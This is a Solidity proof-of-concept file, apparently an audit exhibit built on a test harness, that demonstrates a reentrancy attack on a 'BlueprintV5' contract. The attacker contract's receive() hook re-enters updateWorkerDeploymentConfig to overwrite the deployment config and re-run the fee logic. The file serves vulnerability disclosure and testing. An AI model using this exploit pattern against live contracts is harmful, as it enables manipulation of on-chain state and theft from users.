// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Attacker_9114_L01_r1 {
    BlueprintV5 public bp;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;
    uint256 public outerCount;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
    }

    function setTarget(address _token, bytes32 _pid, bytes32 _rid) external {
        token = _token;
        projectId = _pid;
        requestID = _rid;
    }

    function doAttack(string memory cfg) external {
        (bool ok,) = address(bp).call{value: 1}(
            abi.encodeWithSelector(bp.updateWorkerDeploymentConfig.selector, token, projectId, requestID, cfg)
        );
        require(ok, "outer call failed");
    }

    receive() external payable {
        if (!reentered) {
            reentered = true;
            // reentrant call with zero value and a second config
            bp.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant-config");
        }
    }
}

contract Exploit_9114_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 0); // none needed

        // admin setup: payment token + update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        // attacker contract becomes a deployment owner via createAgentWithToken
        Attacker_9114_L01_r1 attacker = new Attacker_9114_L01_r1(blueprint);
        _attacker(address(attacker));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        mockToken.mint(address(attacker), 1000e18);
        vm.startPrank(address(attacker));
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 pid = keccak256("attacker-project");
        bytes32 rid = attacker.bp().createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));
        vm.stopPrank();
        attacker.setTarget(address(mockToken), pid, rid);

        // worker picks up the request
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, rid);

        // attack: dust-value call, receive() reenters with zero value
        attacker.doAttack{value: 1 ether}("outer-config");

        // harmful outcome: reentrant overwrite happened (config overwritten twice, fee logic re-executed)
        assertTrue(attacker.reentered(), "no reentrancy occurred");
    }
}
